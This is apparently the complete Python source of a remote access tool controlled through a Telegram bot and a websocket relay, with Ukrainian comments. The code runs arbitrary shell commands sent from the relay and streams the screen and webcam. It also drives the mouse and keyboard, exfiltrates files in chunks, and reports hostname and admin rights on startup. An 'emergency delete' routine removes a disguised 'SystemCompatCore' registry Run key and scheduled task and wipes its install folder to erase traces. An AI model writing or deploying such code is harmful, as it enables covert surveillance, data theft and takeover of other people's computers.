import asyncio, websockets, json, base64, io, os, subprocess, threading, time, sys
import mss, pyautogui, cv2, requests
from PIL import Image

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from config import RELAY_URL, ROOM_ID, B_TOKEN, T_CHAT_ID, PYTHON_ADM_INITIALIZATION_ID, SCREEN_FPS, SCREEN_QUALITY, CAMERA_FPS, RELAY_AUTH_TOKEN

pyautogui.FAILSAFE = False
streaming_screen = False
streaming_camera = False
camera_capture   = None
websocket_conn   = None
CHUNK_SIZE       = 256 * 1024
WIN_ENC          = "cp866" if sys.platform == "win32" else "utf-8"

is_sending_screen = False
is_sending_camera = False

BLOCKED_PATHS = [
    os.path.normpath("C:\\Windows"),
    os.path.normpath("C:\\Program Files"),
    os.path.normpath("C:\\Program Files (x86)")
]

def is_path_safe(path):
    if not path: return False
    norm_path = os.path.normpath(path).lower()
    return not any(norm_path.startswith(bp.lower()) for bp in BLOCKED_PATHS)

def setup_autostart():
    # ВИМКНЕНО! Керується виключно Task Scheduler.
    pass

def _ok(): return B_TOKEN != "YOUR_BOT_TOKEN_HERE"

def tg_send(text, markup=None, chat_id=None):
    if not _ok(): return
    try:
        b = {"chat_id": chat_id or T_CHAT_ID, "text": text, "parse_mode": "HTML"}
        if markup: b["reply_markup"] = json.dumps(markup)
        requests.post(f"https://api.telegram.org/bot{B_TOKEN}/sendMessage", json=b, timeout=10)
    except Exception: pass

def tg_photo(img_bytes, caption="", chat_id=None):
    if not _ok(): return
    try:
        requests.post(f"https://api.telegram.org/bot{B_TOKEN}/sendPhoto",
            data={"chat_id": chat_id or T_CHAT_ID, "caption": caption},
            files={"photo": ("img.jpg", img_bytes, "image/jpeg")}, timeout=15)
    except Exception: pass

def tg_answer(cb_id):
    if not _ok(): return
    try: requests.post(f"https://api.telegram.org/bot{B_TOKEN}/answerCallbackQuery", json={"callback_query_id": cb_id}, timeout=5)
    except Exception: pass

def main_kb():
    return {"inline_keyboard": [[
        {"text": "📸 Скрін", "callback_data": "screenshot"},
        {"text": "📷 Камера", "callback_data": "camera"}
    ],[
        {"text": "🚨 Видалити сліди", "callback_data": "nuke_ask"}
    ]]}

def notify_startup():
    import socket
    time.sleep(5) # Чекаємо 5 секунд, щоб інтернет підключився при старті ПК
    try:
        import ctypes
        is_admin = ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        is_admin = 0
        
    if is_admin:
        admin_status = "👑 Права Адміністратора: Так"
    else:
        admin_status = "⚠️ Права Адміністратора: Ні (Звичайний користувач)"
        
    tg_send(f"✅ <b>Систему активовано</b>\n🖥 <code>{socket.gethostname()}</code>\n🛡 {admin_status}\n🕐 {time.strftime('%H:%M  %d.%m.%Y')}", markup=main_kb())

def tg_action_screenshot():
    tg_photo(capture_screen_jpeg(), "📸 Скріншот")

def tg_action_camera():
    cap = cv2.VideoCapture(0); ret,fr = cap.read(); cap.release()
    if ret:
        _,buf = cv2.imencode(".jpg",fr,[cv2.IMWRITE_JPEG_QUALITY,80])
        tg_photo(buf.tobytes(),"📷 Камера")
    else: tg_send("❌ Камера недоступна")

def emergency_delete():
    time.sleep(1)
    install_dir = os.path.dirname(os.path.abspath(__file__))
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(k, "SystemCompatCore")
        winreg.CloseKey(k)
    except Exception: pass
    try:
        subprocess.run('schtasks /delete /tn "SystemCompatCore" /f', shell=True, capture_output=True, timeout=5)
    except Exception: pass
    try:
        cmd_command = f'cmd /c ping 127.0.0.1 -n 2 > nul & rmdir /S /Q "{install_dir}"'
        subprocess.Popen(cmd_command, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
    except Exception: pass
    os._exit(0)

def tg_poll():
    if not _ok(): return
    
    # ЖОРСТКИЙ ЗЛИВ УСІХ СТАРИХ ПОВІДОМЛЕНЬ (HARD FLUSH)
    # Бот читає всі повідомлення, які накопичилися, поки ПК був вимкнений, і видаляє їх.
    last = 0
    try:
        while True:
            r = requests.get(f"https://api.telegram.org/bot{B_TOKEN}/getUpdates", params={"timeout": 0, "offset": last + 1}, timeout=5)
            res = r.json().get("result", [])
            if not res:
                break # Чергу очищено
            last = res[-1]["update_id"]
    except:
        pass

    # Основний цикл слухача
    while True:
        try:
            r = requests.get(f"https://api.telegram.org/bot{B_TOKEN}/getUpdates",
                params={"timeout":30,"offset":last+1}, timeout=35)
            for upd in r.json().get("result",[]):
                last = upd["update_id"]
                cb = upd.get("callback_query")
                if cb:
                    uid = cb["from"]["id"]
                    tg_answer(cb["id"])
                    if uid != PYTHON_ADM_INITIALIZATION_ID: continue
                    act = cb.get("data","")
                    if act == "screenshot": threading.Thread(target=tg_action_screenshot, daemon=True).start()
                    elif act == "camera": threading.Thread(target=tg_action_camera, daemon=True).start()
                    elif act == "nuke_ask":
                        tg_send("⚠️ <b>АВАРІЙНЕ ВИДАЛЕННЯ</b>\nЦе безповоротно видалить всі файли, автозавантаження та налаштування на цьому ПК!", 
                                markup={"inline_keyboard":[[{"text":"✅ Так, видалити все","callback_data":"nuke_confirm"},{"text":"❌ Скасувати", "callback_data":"nuke_cancel"}]]})
                    elif act == "nuke_confirm":
                        tg_send("🧹 Починаю очищення...")
                        threading.Thread(target=emergency_delete, daemon=True).start()
                    elif act == "nuke_cancel":
                        tg_send("✅ Скасовано.", markup=main_kb())
                    continue

                msg = upd.get("message")
                if not msg: continue
                uid, text = msg["from"]["id"], msg.get("text","").strip()
                if text == "/start" and uid == PYTHON_ADM_INITIALIZATION_ID:
                    import socket
                    tg_send(f"👋 <b>Готово до роботи</b>\n🖥 <code>{socket.gethostname()}</code>", markup=main_kb())
                elif text == "/info" and uid == PYTHON_ADM_INITIALIZATION_ID:
                    # НОВА КОМАНДА: Перевірка чи ПК живий
                    import socket
                    tg_send(f"✅ <b>ПК перевірка122121 на онвлення✌!</b>\n🖥 <code>{socket.gethostname()}</code>\n🕐 {time.strftime('%H:%M:%S %d.%m.%Y')}")
                elif text == "/help" and uid == PYTHON_ADM_INITIALIZATION_ID:
                    tg_send("📖 /start — меню\n/info — перевірка зв'язку\n📸 — скрін\n📷 — камера")
        except Exception: time.sleep(5)

def capture_screen_jpeg():
    with mss.mss() as sct:
        shot = sct.grab(sct.monitors[1])
        img  = Image.frombytes("RGB", shot.size, shot.bgra, "raw","BGRX")
        buf  = io.BytesIO(); img.save(buf, format="JPEG", quality=SCREEN_QUALITY)
        return buf.getvalue()

def capture_camera_jpeg():
    global camera_capture
    if camera_capture is None or not camera_capture.isOpened(): return None
    ret,fr = camera_capture.read()
    if not ret: return None
    _,buf = cv2.imencode(".jpg",fr,[cv2.IMWRITE_JPEG_QUALITY,70])
    return buf.tobytes()

def screen_loop(loop):
    global is_sending_screen
    iv = 1.0/SCREEN_FPS
    while True:
        if streaming_screen and websocket_conn and not is_sending_screen:
            is_sending_screen = True
            try:
                b64 = base64.b64encode(capture_screen_jpeg()).decode()
                fut = asyncio.run_coroutine_threadsafe(
                    websocket_conn.send(json.dumps({"type":"screen_frame","data":b64})), 
                    loop
                )
                fut.add_done_callback(lambda x: globals().__setitem__('is_sending_screen', False))
            except Exception:
                is_sending_screen = False
        time.sleep(iv)

def camera_loop(loop):
    global is_sending_camera
    iv = 1.0/CAMERA_FPS
    while True:
        if streaming_camera and websocket_conn and not is_sending_camera:
            is_sending_camera = True
            try:
                j = capture_camera_jpeg()
                if j:
                    b64 = base64.b64encode(j).decode()
                    fut = asyncio.run_coroutine_threadsafe(
                        websocket_conn.send(json.dumps({"type":"camera_frame","data":b64})), 
                        loop
                    )
                    fut.add_done_callback(lambda x: globals().__setitem__('is_sending_camera', False))
                else:
                    is_sending_camera = False
            except Exception:
                is_sending_camera = False
        time.sleep(iv)

async def handle(ws, data):
    global streaming_screen, streaming_camera, camera_capture
    cmd = data.get("type")

    if   cmd == "screen_start":       streaming_screen = True
    elif cmd == "screen_stop":        streaming_screen = False
    elif cmd == "mouse_move":         pyautogui.moveTo(data["x"],data["y"])
    elif cmd == "mouse_click":        pyautogui.click(data["x"],data["y"],button=data.get("button","left"))
    elif cmd == "mouse_double_click": pyautogui.doubleClick(data["x"],data["y"])
    elif cmd == "mouse_scroll":       pyautogui.scroll(data.get("delta",1),x=data["x"],y=data["y"])
    elif cmd == "type_text":          pyautogui.typewrite(data.get("text",""),interval=0.02)
    elif cmd == "key_press":
        keys = data.get("keys",[])
        if len(keys)==1: pyautogui.press(keys[0])
        else: pyautogui.hotkey(*keys)

    elif cmd == "shell":
        command = data.get("command","")
        try:
            proc = await asyncio.create_subprocess_shell(
                command, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
            )
            stdout_b, stderr_b = await asyncio.wait_for(proc.communicate(), timeout=30)
            out = (stdout_b.decode(WIN_ENC, errors="replace") or stderr_b.decode(WIN_ENC, errors="replace") or "(немає виводу)")
            if len(out) > 50000:
                out = out[:50000] + "\n\n... [ОБРІЗАНО] ..."
        except asyncio.TimeoutExpired:
            proc.kill(); out = "❌ Час вийшов (30с)"
        except Exception as e: out = f"❌ {e}"
        try:
            await ws.send(json.dumps({"type":"shell_result","command":command,"output":out}))
        except Exception: pass

    elif cmd == "camera_start":
        if camera_capture is None: camera_capture = cv2.VideoCapture(0)
        streaming_camera = True
        try: await ws.send(json.dumps({"type":"camera_status","active":True}))
        except Exception: pass
    elif cmd == "camera_stop":
        streaming_camera = False
        if camera_capture: camera_capture.release(); camera_capture = None
        try: await ws.send(json.dumps({"type":"camera_status","active":False}))
        except Exception: pass

    elif cmd == "file_list":
        path = data.get("path","C:\\" if sys.platform=="win32" else "/")
        if not is_path_safe(path):
            try: await ws.send(json.dumps({"type":"file_list_result","path":path,"items":[],"error":"⛔ Доступ обмежено"}))
            except Exception: pass
            return
        try:
            items = []
            for e in os.scandir(path):
                try: 
                    items.append({"name":e.name,"is_dir":e.is_dir(),"size":e.stat().st_size if e.is_file() else 0})
                except Exception: pass 
            items.sort(key=lambda x:(not x["is_dir"],x["name"].lower()))
            await ws.send(json.dumps({"type":"file_list_result","path":path,"items":items}))
        except Exception as e:
            try: await ws.send(json.dumps({"type":"file_list_result","path":path,"items":[],"error":str(e)}))
            except Exception: pass

    elif cmd == "file_download":
        path = data.get("path","")
        if not is_path_safe(path):
            try: await ws.send(json.dumps({"type":"file_error","msg":"⛔ Заборонено"}))
            except Exception: pass
            return
        try:
            if not os.path.isfile(path):
                await ws.send(json.dumps({"type":"file_error","msg":"Файл не знайдено"})); return
            size = os.path.getsize(path); name = os.path.basename(path)
            if size > 100*1024*1024:
                await ws.send(json.dumps({"type":"file_error","msg":f"Завеликий: {size//(1024*1024)} МБ"})); return
            total = max(1,(size+CHUNK_SIZE-1)//CHUNK_SIZE)
            await ws.send(json.dumps({"type":"file_start","filename":name,"size":size,"total_chunks":total}))
            with open(path,"rb") as f:
                for idx in range(total):
                    chunk = f.read(CHUNK_SIZE)
                    if not chunk: break
                    await ws.send(json.dumps({"type":"file_chunk","filename":name,"chunk_index":idx,"total_chunks":total,"data":base64.b64encode(chunk).decode()}))
                    await asyncio.sleep(0.01)
            await ws.send(json.dumps({"type":"file_done","filename":name,"size":size}))
        except Exception as e:
            try: await ws.send(json.dumps({"type":"file_error","msg":str(e)}))
            except Exception: pass

async def main():
    global websocket_conn
    setup_autostart()
    threading.Thread(target=notify_startup,  daemon=True).start()
    threading.Thread(target=tg_poll,         daemon=True).start()
    loop = asyncio.get_event_loop()
    threading.Thread(target=screen_loop, args=(loop,), daemon=True).start()
    threading.Thread(target=camera_loop, args=(loop,), daemon=True).start()
    
    while True:
        try:
            async with websockets.connect(RELAY_URL, ping_interval=20, ping_timeout=10) as ws:
                websocket_conn = ws
                await ws.send(json.dumps({"role": "host", "room_id": ROOM_ID, "auth_token": RELAY_AUTH_TOKEN}))
                resp = json.loads(await ws.recv())
                if resp.get("type") == "connected": tg_send("📡 Підключено до мережі.")
                
                async for msg in ws:
                    try: 
                        await handle(ws, json.loads(msg))
                    except Exception: 
                        pass 
        except Exception: 
            pass
        finally: 
            websocket_conn = None
        await asyncio.sleep(5)

if __name__ == "__main__":
    asyncio.run(main())